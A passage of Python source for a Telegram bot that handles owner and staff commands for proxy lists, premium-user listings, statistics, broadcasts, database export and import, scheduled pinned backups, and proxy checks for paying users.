            f'{ui_note("No valid proxies found")}\n\n'
            f'{ui_cmd("host:port", "no auth")}\n'
            f'{ui_cmd("host:port:user:pass", "with auth")}\n'
            f'{ui_cmd("http://host:port:user:pass", "scheme + auth")}\n'
            f'{ui_cmd("http://user:pass@host:port", "URL auth")}',
            parse_mode="HTML",
        )
        return
    added = []
    existing = {_canonical_proxy(p) or p.strip() for p in current}
    for p in proxy_list:
        if p not in existing:
            current.append(p)
            existing.add(p)
            added.append(p)
    await asyncio.to_thread(_set_system_proxies, current)
    await message.reply(
        f'{ui_head("𝗦𝗬𝗦𝗧𝗘𝗠 𝗣𝗥𝗢𝗫𝗬", E_OK)}\n\n'
        f'{ui_kv("𝗔𝗱𝗱𝗲𝗱", len(added))}\n'
        f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", len(current))}',
        parse_mode="HTML",
    )

async def sys_proxy_handler(message: types.Message):
    if not _is_owner(message.from_user.id):
        return

    if message.reply_to_message and message.reply_to_message.document:
        try:
            file_info = await message.bot.get_file(message.reply_to_message.document.file_id)
            raw = await message.bot.download_file(file_info.file_path)
            data = raw.read() if hasattr(raw, "read") else b""
            text = data.decode("utf-8", errors="ignore")
        except Exception:
            await message.reply(
                f'{ui_head("𝗦𝗬𝗦𝗧𝗘𝗠 𝗣𝗥𝗢𝗫𝗬", E_FAIL)}\n\n'
                f'{ui_note("Failed to read file")}',
                parse_mode="HTML",
            )
            return
        await _sys_proxy_add_bulk(message, text)
        return

    args = message.text.split() if message.text else []
    current = await asyncio.to_thread(_get_system_proxies)

    if len(args) < 2:
        if not current:
            plist = "No system proxies"
        else:
            plist = "\n".join(
                f"<code>{idx}</code>{TAB}<code>{html.escape(p)}</code>"
                for idx, p in enumerate(current, 1)
            )
        await message.reply(
            f'{ui_head("𝗦𝗬𝗦𝗧𝗘𝗠 𝗣𝗥𝗢𝗫𝗬", E_BOLT)}\n\n'
            f'{plist}\n\n'
            f'{ui_cmd("/sys_proxy add host:port[:user:pass] or URL", "add one")}\n'
            f'{ui_cmd("/sys_proxy add", "paste multiple lines")}\n'
            f'{ui_cmd("/sys_proxy", "reply to a .txt file")}\n'
            f'{ui_cmd("/sys_proxy remove 1", "remove by index")}\n'
            f'{ui_cmd("/sys_proxy clear", "remove all")}',
            parse_mode="HTML",
        )
        return

    action = args[1].lower()

    if action == "add":
        full_text = (message.text or "").split(None, 2)
        body = full_text[2] if len(full_text) > 2 else ""
        await _sys_proxy_add_bulk(message, body)

    elif action == "remove" and len(args) >= 3 and args[2].isdigit():
        idx = int(args[2]) - 1
        if 0 <= idx < len(current):
            removed = current.pop(idx)
            await asyncio.to_thread(_set_system_proxies, current)
            await message.reply(
                f'{ui_head("𝗦𝗬𝗦𝗧𝗘𝗠 𝗣𝗥𝗢𝗫𝗬", E_OK)}\n\n'
                f'<b>𝗥𝗲𝗺𝗼𝘃𝗲𝗱</b>{TAB}<code>{html.escape(removed)}</code>\n'
                f'{ui_kv("𝗥𝗲𝗺𝗮𝗶𝗻𝗶𝗻𝗴", len(current))}',
                parse_mode="HTML",
            )
        else:
            await message.reply(
                f'{ui_head("𝗦𝗬𝗦𝗧𝗘𝗠 𝗣𝗥𝗢𝗫𝗬", E_FAIL)}\n\n'
                f'{ui_note("Invalid index")}',
                parse_mode="HTML",
            )

    elif action == "clear":
        await asyncio.to_thread(_set_system_proxies, [])
        await message.reply(
            f'{ui_head("𝗦𝗬𝗦𝗧𝗘𝗠 𝗣𝗥𝗢𝗫𝗬", E_OK)}\n\n'
            f'{ui_note("All system proxies cleared")}',
            parse_mode="HTML",
        )

    else:
        await message.reply(
            f'{ui_head("𝗦𝗬𝗦𝗧𝗘𝗠 𝗣𝗥𝗢𝗫𝗬", E_WARN)}\n\n'
            f'{ui_cmd("/sys_proxy add host:port[:user:pass] or URL", "add one")}\n'
            f'{ui_cmd("/sys_proxy add", "paste multiple lines")}\n'
            f'{ui_cmd("/sys_proxy", "reply to a .txt file")}\n'
            f'{ui_cmd("/sys_proxy remove 1", "remove by index")}\n'
            f'{ui_cmd("/sys_proxy clear", "remove all")}',
            parse_mode="HTML",
        )

# ── Helper: collect all known user IDs ───────────────────────────────────────

def _collect_broadcast_ids() -> list[int]:
    users: set[int] = set()
    try:
        users.update(get_all_known_users())
    except Exception:
        pass
    try:
        for uid in get_all_premium().keys():
            users.add(uid)
    except Exception:
        pass
    ppath = os.path.join(_BOT_DIR, "proxies.json")
    try:
        with open(ppath) as f:
            for k in json.load(f).keys():
                users.add(int(k))
    except Exception:
        pass
    return sorted(users)

# ── /usersp — paginated user list ────────────────────────────────────────────

USERSP_PER_PAGE = 6

def _build_usersp_page(page: int) -> tuple[str, int]:
    all_prem = get_all_premium()
    entries = []
    for uid, pdata in all_prem.items():
        if isinstance(pdata, dict):
            entries.append((uid, pdata))
    entries.sort(key=lambda x: -x[1].get("expiry", 0))
    total = len(entries)
    total_pages = max(1, (total + USERSP_PER_PAGE - 1) // USERSP_PER_PAGE)
    page = max(1, min(page, total_pages))
    start = (page - 1) * USERSP_PER_PAGE
    chunk = entries[start : start + USERSP_PER_PAGE]
    end_idx = min(start + USERSP_PER_PAGE, total)

    shown = f"{start + 1}-{end_idx}"
    lines = [
        f'{ui_head("𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗨𝗦𝗘𝗥𝗦", E_BOLT)}\n\n'
        f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", total)}\n'
        f'{ui_kv("𝗦𝗵𝗼𝘄𝗶𝗻𝗴", shown)}'
    ]
    for i, (uid, pdata) in enumerate(chunk, start=start + 1):
        plan_name = html.escape(str(pdata.get("plan", "—")))
        lines.append(
            f'\n<code>#{i}</code>\n'
            f'{ui_kv("𝗜𝗗", uid)}\n'
            f'{ui_kv("𝗣𝗹𝗮𝗻", plan_name, mono=False)}'
        )
    return "\n".join(lines), total_pages

def _usersp_keyboard(viewer_id: int, page: int, total_pages: int) -> dict:
    prev_data = f"usersp:{viewer_id}:{page - 1}" if page > 1 else "usersp:noop"
    next_data = f"usersp:{viewer_id}:{page + 1}" if page < total_pages else "usersp:noop"
    return {
        "inline_keyboard": [
            [
                {
                    "text": "𝗣𝗿𝗲𝘃",
                    "callback_data": prev_data,
                    "icon_custom_emoji_id": "5445408306669582934",
                },
                {
                    "text": f"{page}/{total_pages}",
                    "callback_data": "usersp:noop",
                },
                {
                    "text": "𝗡𝗲𝘅𝘁",
                    "callback_data": next_data,
                    "icon_custom_emoji_id": "5445408306669582934",
                },
            ],
            [
                {
                    "text": "𝗕𝗮𝗰𝗸",
                    "callback_data": "joined_back",
                    "style": "success",
                    "icon_custom_emoji_id": "5445408306669582934",
                }
            ],
        ]
    }

async def usersp_handler(message: types.Message):
    if not await _is_staff(message.from_user.id):
        return
    text, total_pages = _build_usersp_page(1)
    await message.reply(
        text,
        parse_mode="HTML",
        reply_markup=_usersp_keyboard(message.from_user.id, 1, total_pages),
    )

async def usersp_page_callback(call: types.CallbackQuery):
    if call.data == "usersp:noop":
        await call.answer()
        return
    parts = call.data.split(":")
    if len(parts) != 3:
        await call.answer()
        return
    viewer_id = int(parts[1])
    if call.from_user.id != viewer_id:
        await call.answer("Not your panel", show_alert=True)
        return
    page = int(parts[2])
    text, total_pages = _build_usersp_page(page)
    page = max(1, min(page, total_pages))
    await call.answer()
    try:
        await call.message.edit_text(
            text,
            parse_mode="HTML",
            reply_markup=_usersp_keyboard(viewer_id, page, total_pages),
        )
    except Exception:
        pass

# ── /stats — bot statistics ──────────────────────────────────────────────────

async def stats_handler(message: types.Message):
    if not await _is_staff(message.from_user.id):
        return
    all_prem = await asyncio.to_thread(get_all_premium)
    plans = await asyncio.to_thread(get_all_plans)
    known_ids = await asyncio.to_thread(get_all_known_users)
    premium_ids = set(all_prem.keys())
    all_users = len(premium_ids | set(known_ids))
    non_plan = all_users - len(premium_ids)
    total_users = len(premium_ids)
    now = time.time()
    active = 0
    plan_counts: dict[str, int] = {}
    for p in all_prem.values():
        if not isinstance(p, dict):
            continue
        if p.get("expiry", 0) > now:
            active += 1
            pname = str(p.get("plan", "Unknown"))
            plan_counts[pname] = plan_counts.get(pname, 0) + 1
    expired = total_users - active

    plan_lines = "\n".join(
        ui_kv(html.escape(name), count)
        for name, count in sorted(plan_counts.items())
    ) if plan_counts else f'{ui_note("No active plans")}'

    text = (
        f'{ui_head("𝗕𝗢𝗧 𝗦𝗧𝗔𝗧𝗜𝗦𝗧𝗜𝗖𝗦", E_SPARKLE)}\n\n'
        f'{ui_section("𝗢𝘃𝗲𝗿𝘃𝗶𝗲𝘄", E_STAR)}\n'
        f'{ui_kv("𝗧𝗼𝘁𝗮𝗹 𝗨𝘀𝗲𝗿𝘀", all_users)}\n'
        f'{ui_kv("𝗣𝗹𝗮𝗻 𝗨𝘀𝗲𝗿𝘀", total_users)}\n'
        f'{ui_kv("𝗡𝗼𝗻-𝗣𝗹𝗮𝗻", non_plan)}\n'
        f'{ui_kv("𝗔𝗰𝘁𝗶𝘃𝗲", active)}\n'
        f'{ui_kv("𝗘𝘅𝗽𝗶𝗿𝗲𝗱", expired)}\n\n'
        f'{ui_section("𝗔𝗰𝘁𝗶𝘃𝗲 𝗣𝗹𝗮𝗻𝘀")}\n'
        f'{plan_lines}'
    )
    await message.reply(text, parse_mode="HTML", reply_markup=back_button)

# ── /broad — broadcast to all users ──────────────────────────────────────────

async def broad_handler(message: types.Message):
    if not _is_owner(message.from_user.id):
        return

    args = message.text.split(maxsplit=1) if message.text else []
    text_payload = args[1].strip() if len(args) > 1 else ""
    reply_msg = message.reply_to_message

    if not text_payload and not reply_msg:
        await message.reply(
            f'{ui_head("𝗕𝗥𝗢𝗔𝗗𝗖𝗔𝗦𝗧", E_BOLT)}\n\n'
            f'{ui_cmd("/broad [message]", "send to every known user")}\n'
            f'{ui_note("Or reply to any message with /broad to copy it")}',
            parse_mode="HTML",
        )
        return

    user_ids = _collect_broadcast_ids()
    total = len(user_ids)

    status_msg = await message.reply(
        f'{ui_head("𝗕𝗥𝗢𝗔𝗗𝗖𝗔𝗦𝗧𝗜𝗡𝗚", E_LOADING)}\n\n'
        f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", total)}',
        parse_mode="HTML",
    )

    sent = 0
    failed = 0
    for uid in user_ids:
        try:
            if reply_msg:
                await bot.copy_message(
                    chat_id=uid,
                    from_chat_id=reply_msg.chat.id,
                    message_id=reply_msg.message_id,
                )
            else:
                try:
                    await bot.send_message(uid, text_payload, parse_mode="HTML")
                except Exception:
                    await bot.send_message(uid, html.escape(text_payload))
            sent += 1
        except Exception:
            failed += 1
        await asyncio.sleep(0.05)

    done_text = (
        f'{ui_head("𝗕𝗥𝗢𝗔𝗗𝗖𝗔𝗦𝗧 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘", E_OK)}\n\n'
        f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", total)}\n'
        f'{ui_kv("𝗦𝗲𝗻𝘁", sent)}\n'
        f'{ui_kv("𝗙𝗮𝗶𝗹𝗲𝗱", failed)}'
    )
    try:
        await status_msg.edit_text(done_text, parse_mode="HTML")
    except Exception:
        await message.reply(done_text, parse_mode="HTML")

# ── /export — dump the whole DB to a JSON document ──────────────────────────

async def export_handler(message: types.Message):
    if not _is_owner(message.from_user.id):
        return

    status = await message.reply(
        f'{ui_head("𝗗𝗕 𝗘𝗫𝗣𝗢𝗥𝗧", E_LOADING)}\n\n'
        f'{ui_note("Dumping tables…")}',
        parse_mode="HTML",
    )

    try:
        dump = await asyncio.to_thread(dump_all_to_dict)
    except Exception as e:
        logger.exception("DB export failed")
        await status.edit_text(
            f'{ui_head("𝗘𝗫𝗣𝗢𝗥𝗧 𝗙𝗔𝗜𝗟𝗘𝗗", E_FAIL)}\n\n'
            f'{ui_note("Database dump aborted")}\n'
            f'<code>{html.escape(_safe_err(e))}</code>',
            parse_mode="HTML",
        )
        return

    payload = json.dumps(dump, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    bio = io.BytesIO(payload)
    bio.name = f"db_export_{int(time.time())}.json"

    counts = {
        k: (len(v) if isinstance(v, list) else len(v) if isinstance(v, dict) else "-")
        for k, v in dump.items() if k != "__version__"
    }
    summary_lines = [ui_kv(k, c) for k, c in counts.items()]
    caption = (
        f'{ui_head("𝗗𝗕 𝗘𝗫𝗣𝗢𝗥𝗧", E_OK)}\n\n'
        + "\n".join(summary_lines)
        + f'\n\n{ui_kv("𝗦𝗶𝘇𝗲", f"{len(payload)} B")}'
    )

    await message.reply_document(types.InputFile(bio), caption=caption, parse_mode="HTML")
    try:
        await status.delete()
    except Exception:
        pass

# ── /import — wipe and restore the DB from an export document ───────────────

async def import_handler(message: types.Message):
    if not _is_owner(message.from_user.id):
        return

    args = (message.text or "").split()
    confirmed = len(args) > 1 and args[1].lower() == "confirm"

    reply = message.reply_to_message
    if not reply or not reply.document:
        await message.reply(
            f'{ui_head("𝗗𝗕 𝗜𝗠𝗣𝗢𝗥𝗧", E_BOLT)}\n\n'
            f'{ui_note("Reply to a DB export .json / .json.gz")}\n'
            f'{ui_cmd("/import confirm", "restore every table")}',
            parse_mode="HTML",
        )
        return

    if not confirmed:
        await message.reply(
            f'{ui_head("𝗖𝗢𝗡𝗙𝗜𝗥𝗠 𝗥𝗘𝗤𝗨𝗜𝗥𝗘𝗗", E_WARN)}\n\n'
            f'{ui_note("This wipes all tables")}\n'
            f'{ui_cmd("/import confirm", "run the restore")}',
            parse_mode="HTML",
        )
        return

    try:
        file_info = await message.bot.get_file(reply.document.file_id)
        raw = await message.bot.download_file(file_info.file_path)
        data = raw.read() if hasattr(raw, "read") else b""
        # Scheduled pinned backups are .json.gz; manual /export stays .json.
        # Both decode to the same dict for restore_all_from_dict.
        if (reply.document.file_name or "").endswith(".gz"):
            data = gzip.decompress(data)
        dump = json.loads(data.decode("utf-8", errors="strict"))
    except Exception as e:
        await message.reply(
            f'{ui_head("𝗜𝗠𝗣𝗢𝗥𝗧 𝗙𝗔𝗜𝗟𝗘𝗗", E_FAIL)}\n\n'
            f'{ui_note("Unreadable file")}\n'
            f'<code>{html.escape(_safe_err(e))}</code>',
            parse_mode="HTML",
        )
        return

    if not isinstance(dump, dict) or dump.get("__version__") != DUMP_VERSION:
        await message.reply(
            f'{ui_head("𝗜𝗠𝗣𝗢𝗥𝗧 𝗙𝗔𝗜𝗟𝗘𝗗", E_FAIL)}\n\n'
            f'{ui_note("Version mismatch")}\n'
            f'{ui_kv("𝗘𝘅𝗽𝗲𝗰𝘁𝗲𝗱", DUMP_VERSION)}',
            parse_mode="HTML",
        )
        return

    status = await message.reply(
        f'{ui_head("𝗗𝗕 𝗜𝗠𝗣𝗢𝗥𝗧", E_LOADING)}\n\n'
        f'{ui_note("Restoring…")}',
        parse_mode="HTML",
    )

    try:
        counts = await asyncio.to_thread(restore_all_from_dict, dump)
    except Exception as e:
        logger.exception("DB import failed")
        await status.edit_text(
            f'{ui_head("𝗜𝗠𝗣𝗢𝗥𝗧 𝗙𝗔𝗜𝗟𝗘𝗗", E_FAIL)}\n\n'
            f'{ui_note("Restore aborted")}\n'
            f'<code>{html.escape(_safe_err(e))}</code>',
            parse_mode="HTML",
        )
        return

    lines = [ui_kv(k, v) for k, v in counts.items()]
    await status.edit_text(
        f'{ui_head("𝗜𝗠𝗣𝗢𝗥𝗧 𝗗𝗢𝗡𝗘", E_OK)}\n\n'
        + "\n".join(lines)
        + f'\n\n{ui_note("Caches cleared")}',
        parse_mode="HTML",
    )

# ── Scheduled DB backup (pinned, replaced every DB_EXPORT_INTERVAL) ─────────
# The tiny old document edit trick Telegram offers cannot rewrite a document,
# so "editing the database file" means: delete our previous pinned backup,
# upload a fresh one, pin it, remember its message id in bot_settings.

_DB_EXPORT_GROUP_ID = int(os.getenv("DB_EXPORT_GROUP_ID", "0") or 0)
_DB_EXPORT_INTERVAL = max(
    600.0, float(os.getenv("DB_EXPORT_INTERVAL", "7200") or 7200))
_DB_EXPORT_PIN_KEY = "db_export_pin_id"
_DB_EXPORT_BOOT_DELAY = 60.0


def _db_export_caption(meta: dict) -> str:
    stamp = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    lines = [ui_kv("𝗗𝗮𝘁𝗲", stamp)]
    for table, info in meta.get("tables", {}).items():
        row_note = f'{info["rows"]}/{info["total"]}' if info.get("capped") \
            else f'{info["total"]}'
        tail = " ⚠" if info.get("capped") else ""
        lines.append(ui_kv(table.replace("_", " ").title(), f"{row_note}{tail}"))
    if meta.get("files"):
        lines.append(ui_kv("Files", ", ".join(meta["files"])))
    lines.append(ui_kv("𝗦𝗶𝘇𝗲", f"{meta.get('bytes', 0) / 1_048_576:.1f} MB"))
    return (
        f'{ui_head("𝗗𝗔𝗧𝗔𝗕𝗔𝗦𝗘 𝗕𝗔𝗖𝗞𝗨𝗣", E_OK)}\n\n'
        + "\n".join(lines)
        + f'\n\n{ui_note("Auto-pinned dump. Restore with /import confirm")}'
    )


async def _db_export_job() -> str | None:
    """Build + send + pin one backup. Returns a status string for callers."""
    if not _DB_EXPORT_GROUP_ID:
        return "DB_EXPORT_GROUP_ID is not set"

    def _build() -> tuple[str, dict]:
        path = os.path.join(tempfile.gettempdir(),
                            f"db_export_{int(time.time())}.json.gz")
        meta = stream_dump_to_json_gz(path)
        return path, meta

    t0 = time.perf_counter()
    path, meta = await asyncio.to_thread(_build)
    try:
        with open(path, "rb") as fh:
            sent = await bot.send_document(
                _DB_EXPORT_GROUP_ID,
                types.InputFile(fh),
                caption=_db_export_caption(meta),
                parse_mode="HTML",
                disable_notification=True,
            )
    except Exception as e:
        logger.error("DB backup send failed: %s (%.1fs)", e,
                     time.perf_counter() - t0)
        return f"send failed: {_safe_err(e, 150)}"
    finally:
        try:
            os.remove(path)
        except Exception:
            pass

    old_id = await asyncio.to_thread(db_get_setting, _DB_EXPORT_PIN_KEY, None)
    # Un-pin everything (best effort) so stale ids can never leave a rotten
    # backup pinned, then delete the previous backup document itself.
    try:
        await bot.unpin_all_chat_messages(_DB_EXPORT_GROUP_ID)
    except Exception as e:
        logger.warning("DB backup unpin-all failed: %s", e)
    if old_id and str(old_id).isdigit():
        try:
            await bot.delete_message(_DB_EXPORT_GROUP_ID, int(old_id))
        except Exception:
            pass

    try:
        await sent.pin(disable_notification=False)
    except Exception as e:
        logger.warning("DB backup pin failed: %s", e)
    await asyncio.to_thread(
        db_set_setting, _DB_EXPORT_PIN_KEY, str(sent.message_id))

    took = time.perf_counter() - t0
    logger.info(
        "DB backup pinned: msg=%s size=%.1fMB took=%.1fs tables=%s",
        sent.message_id, meta.get("bytes", 0) / 1_048_576, took,
        {k: v["rows"] for k, v in meta.get("tables", {}).items()},
    )
    return "ok"


async def _db_export_loop() -> None:
    if not _DB_EXPORT_GROUP_ID:
        logger.info("DB backup loop disabled: DB_EXPORT_GROUP_ID unset")
        return
    await asyncio.sleep(_DB_EXPORT_BOOT_DELAY)
    while True:
        try:
            await _db_export_job()
        except Exception:
            logger.exception("DB backup job crashed")
        await asyncio.sleep(_DB_EXPORT_INTERVAL)


MAX_PROXY_DISPLAY = 10

async def _proxy_text(uid: int) -> str:
    proxies = await asyncio.to_thread(get_user_proxies, uid)
    text = (
        f'{ui_head("𝗣𝗥𝗢𝗫𝗬", E_GEAR)}\n\n'
        f'{ui_cmd("/setproxy host:port[:user:pass] or URL", "add proxy")}\n'
        f'{ui_cmd("/chkproxy", "check + remove dead")}\n'
        f'{ui_cmd("/rmproxy host:port[:user:pass] or URL", "remove proxy")}\n'
        f'{ui_cmd("/rmproxy all", "remove all")}'
    )
    if not proxies:
        return f'{text}\n\n{ui_note("No proxies set")}'
    shown = proxies[:MAX_PROXY_DISPLAY]
    lines = []
    for i, p in enumerate(shown, 1):
        lines.append(f"<code>{i}</code>{TAB}<code>{html.escape(p)}</code>")
    text += (
        f'\n\n{ui_section("𝗦𝗮𝘃𝗲𝗱")}\n'
        f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", len(proxies))}\n\n'
        + "\n".join(lines)
    )
    if len(proxies) > MAX_PROXY_DISPLAY:
        shown_label = f"Showing {MAX_PROXY_DISPLAY}/{len(proxies)}"
        text += f"\n\n{ui_note(shown_label)}"
    return text

async def proxy_handler(message: types.Message):
    if not await _require_plan(message):
        return
    uid = message.from_user.id
    await message.reply(
        await _proxy_text(uid),
        parse_mode="HTML",
    )

async def setproxy_handler(message: types.Message):
    """/setproxy — add proxies from inline text, or reply to a .txt file with it."""
    if not await _require_plan(message):
        return
    parts = (message.text or "").split(maxsplit=1)
    if len(parts) > 1 and parts[1].strip():
        source = parts[1]
    elif message.reply_to_message and message.reply_to_message.document:
        source = await _read_reply_document_text(message)
    else:
        source = ""
    if not source.strip():
        await message.reply(
            f'{ui_head("𝗦𝗘𝗧 𝗣𝗥𝗢𝗫𝗬", E_BOLT)}\n\n'
            f'{ui_cmd("host:port", "no auth")}\n'
            f'{ui_cmd("host:port:user:pass", "with auth")}\n'
            f'{ui_cmd("http://host:port:user:pass", "scheme + auth")}\n'
            f'{ui_cmd("http://user:pass@host:port", "URL auth")}\n\n'
            f'{ui_note("One per line to add several, or reply to a .txt file with /setproxy")}',
            parse_mode="HTML",
        )
        return
    await _add_proxies_bulk(message, source)

def _parse_proxy_lines(text: str) -> list[str]:
    """Canonicalise every valid proxy line. Accepts all shapes in
    _parse_proxy_parts() and silently skips comments / junk."""
    proxies: list[str] = []
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        canon = _canonical_proxy(line)
        if canon:
            proxies.append(canon)
    return list(dict.fromkeys(proxies))

_pxy_check_inflight: set[int] = set()

async def _check_user_proxies(uid: int, status_msg: types.Message) -> None:
    """Validate every saved proxy, drop the dead ones, render progress + summary.

    Shared by /chkproxy only — no button entry point.
    """
    proxies = await asyncio.to_thread(get_user_proxies, uid)
    total = len(proxies)
    if not proxies:
        try:
            await status_msg.edit_text(
                f'{ui_head("𝗖𝗛𝗘𝗖𝗞 𝗣𝗥𝗢𝗫𝗬", E_GEAR)}\n\n'
                f'{ui_note("No proxies to check")}\n\n'
                f'{ui_cmd("/setproxy host:port[:user:pass] or URL", "add one")}',
                parse_mode="HTML",
            )
        except Exception:
            pass
        return

    async def _render(done: int, alive: int, dead: int, force: bool = False) -> None:
        if not force and not _claim_progress_edit_slot():
            return
        try:
            await status_msg.edit_text(
                f'{ui_head("𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚 𝗣𝗥𝗢𝗫𝗜𝗘𝗦", E_LOADING)}\n\n'
                f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", total)}\n'
                f'{ui_kv("𝗗𝗼𝗻𝗲", done)}\n'
                f'{ui_kv("𝗔𝗹𝗶𝘃𝗲", alive)}\n'
                f'{ui_kv("𝗗𝗲𝗮𝗱", dead)}',
                parse_mode="HTML",
            )
        except Exception:
            pass

    await _render(0, 0, 0, force=True)

    # Shared keep-alive session, 8s cap per probe. 60 at a time keeps a
    # 300-proxy list under ~40s worst case and still finishes a normal
    # user's list in a couple of seconds.
    sem = asyncio.Semaphore(60)
    state = {"done": 0, "alive": 0, "dead": 0}
    lock = asyncio.Lock()

    async def _check(p):
        async with sem:
            r = await validate_proxy(p)
        async with lock:
            state["done"] += 1
            if isinstance(r, Exception) or r.get("status") != "Alive":
                state["dead"] += 1
            else:
                state["alive"] += 1
        return r

    tasks = [asyncio.create_task(_check(p)) for p in proxies]
    while any(not t.done() for t in tasks):
        await asyncio.sleep(2.5)
        async with lock:
            snapshot = (state["done"], state["alive"], state["dead"])
        await _render(*snapshot)
    results = await asyncio.gather(*tasks, return_exceptions=True)

    alive: list[str] = []
    dead: list[str] = []
    for p, r in zip(proxies, results):
        if isinstance(r, Exception) or not isinstance(r, dict) or r.get("status") != "Alive":
            dead.append(p)
        else:
            alive.append(p)

    if dead:
        def _drop_dead() -> None:
            for p in dead:
                try:
                    remove_user_proxy(uid, p)
                except Exception:
                    pass

        await asyncio.to_thread(_drop_dead)

    text = (
        f'{ui_head("𝗣𝗥𝗢𝗫𝗬 𝗖𝗛𝗘𝗖𝗞", E_OK)}\n\n'
        f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", total)}\n'
        f'{ui_kv("𝗔𝗹𝗶𝘃𝗲", len(alive))}\n'
        f'{ui_kv("𝗗𝗲𝗮𝗱", len(dead))}'
    )
    if dead:
        text += f"\n\n{ui_note('Dead proxies were removed')}"
        shown = "\n".join(f"<code>{html.escape(p)}</code>" for p in dead[:10])
        text += f"\n\n{shown}"
        if len(dead) > 10:
            more_label = f"+{len(dead) - 10} more"
            text += f"\n{ui_note(more_label)}"
    try:
        await status_msg.edit_text(text, parse_mode="HTML")
    except Exception:
        pass

async def chkproxy_handler(message: types.Message):
    """/chkproxy — validate every saved proxy and drop the dead ones."""
    if not await _require_plan(message):
        return
    uid = message.from_user.id
    if uid in _pxy_check_inflight:
        await message.reply(
            f'{ui_head("𝗖𝗛𝗘𝗖𝗞 𝗣𝗥𝗢𝗫𝗬", E_WARN)}\n\n'
            f'{ui_note("A check is already running")}',
            parse_mode="HTML",
        )
        return
    proxies = await asyncio.to_thread(get_user_proxies, uid)
    if not proxies:
        await message.reply(
            f'{ui_head("𝗖𝗛𝗘𝗖𝗞 𝗣𝗥𝗢𝗫𝗬", E_GEAR)}\n\n'
            f'{ui_note("No proxies to check")}\n\n'
            f'{ui_cmd("/setproxy host:port[:user:pass] or URL", "add one")}',
            parse_mode="HTML",
        )
        return

    _pxy_check_inflight.add(uid)
    try:
        status_msg = await message.reply(
            f'{ui_head("𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚 𝗣𝗥𝗢𝗫𝗜𝗘𝗦", E_LOADING)}\n\n'
            f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", len(proxies))}',
            parse_mode="HTML",
        )
        await _check_user_proxies(uid, status_msg)
    finally:
        _pxy_check_inflight.discard(uid)

async def _add_proxies_bulk(message: types.Message, raw_text: str):
    uid = message.from_user.id
    proxy_list = _parse_proxy_lines(raw_text)
    if not proxy_list:
        await message.reply(
            f'{ui_head("𝗔𝗗𝗗 𝗣𝗥𝗢𝗫𝗬", E_FAIL)}\n\n'
            f'{ui_note("No valid proxies found")}\n\n'
            f'{ui_cmd("host:port", "no auth")}\n'
            f'{ui_cmd("host:port:user:pass", "with auth")}\n'
            f'{ui_cmd("http://host:port:user:pass", "scheme + auth")}\n'
            f'{ui_cmd("http://user:pass@host:port", "URL auth")}',
            parse_mode="HTML",
        )
        return

    if len(proxy_list) == 1:
        proxy_str = proxy_list[0]
        checking = await message.reply(
            f'{ui_head("𝗩𝗔𝗟𝗜𝗗𝗔𝗧𝗜𝗡𝗚", E_LOADING)}\n\n'
            f'{ui_note("Checking proxy")}',
            parse_mode="HTML",
        )
        result = await validate_proxy(proxy_str)
        if result["status"] == "Alive":
            await asyncio.to_thread(add_user_proxy, uid, proxy_str)
            ip_display = result.get("ip") or "N/A"
            ping = result.get("response_time") or "N/A"
            tls_display = result.get("tls") or ""
            tls_line = (
                f'\n<b>𝗧𝗟𝗦</b>{TAB}<code>{html.escape(str(tls_display))}</code>'
                if tls_display else ""
            )
            await checking.edit_text(
                f'{ui_head("𝗣𝗥𝗢𝗫𝗬 𝗔𝗗𝗗𝗘𝗗", E_OK)}\n\n'
                f'<b>𝗣𝗿𝗼𝘅𝘆</b>{TAB}<code>{html.escape(proxy_str)}</code>\n'
                f'<b>𝗜𝗣</b>{TAB}<code>{html.escape(str(ip_display))}</code>\n'
                f'<b>𝗣𝗶𝗻𝗴</b>{TAB}<code>{html.escape(str(ping))}</code>'
                f'{tls_line}',
                parse_mode="HTML",
            )
        else:
            err = result.get("error") or "Connection failed"
            await checking.edit_text(
                f'{ui_head("𝗣𝗥𝗢𝗫𝗬 𝗗𝗘𝗔𝗗", E_FAIL)}\n\n'
                f'<b>𝗣𝗿𝗼𝘅𝘆</b>{TAB}<code>{html.escape(proxy_str)}</code>\n'
                f'<b>𝗘𝗿𝗿𝗼𝗿</b>{TAB}<code>{html.escape(str(err))}</code>',
                parse_mode="HTML",
            )
        return

    total = len(proxy_list)
    status_msg = await message.reply(
        f'{ui_head("𝗩𝗔𝗟𝗜𝗗𝗔𝗧𝗜𝗡𝗚", E_LOADING)}\n\n'
        f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", total)}',
        parse_mode="HTML",
    )

    sem = asyncio.Semaphore(40)
    done = 0

    async def check_one(p: str):
        nonlocal done
        async with sem:
            r = await validate_proxy(p)
        done += 1
        return p, r

    tasks = [asyncio.create_task(check_one(p)) for p in proxy_list]
    while any(not t.done() for t in tasks):
        await asyncio.sleep(2.5)
        if not _claim_progress_edit_slot():
            continue
        try:
            await status_msg.edit_text(
                f'{ui_head("𝗩𝗔𝗟𝗜𝗗𝗔𝗧𝗜𝗡𝗚", E_LOADING)}\n\n'
                f'{ui_kv("𝗧𝗼𝘁𝗮𝗹", total)}\n'
                f'{ui_kv("𝗗𝗼𝗻𝗲", done)}',
                parse_mode="HTML",
            )
        except Exception:
            pass
    results = await asyncio.gather(*tasks, return_exceptions=True)

    active: list[str] = []
    dead = 0
    for p, r in zip(proxy_list, results):
        if isinstance(r, tuple):
            p, res = r
            if isinstance(res, dict) and res.get("status") == "Alive":
                active.append(p)
                continue
        dead += 1

    if active:
        def _save() -> None:
            for p in active:
                try:
                    add_user_proxy(uid, p)
                except Exception:
                    pass

        await asyncio.to_thread(_save)
    alive = len(active)

    await status_msg.edit_text(
        f'{ui_head("𝗠𝗔𝗦𝗦 𝗣𝗥𝗢𝗫𝗬 𝗔𝗗𝗗", E_OK)}\n\n'
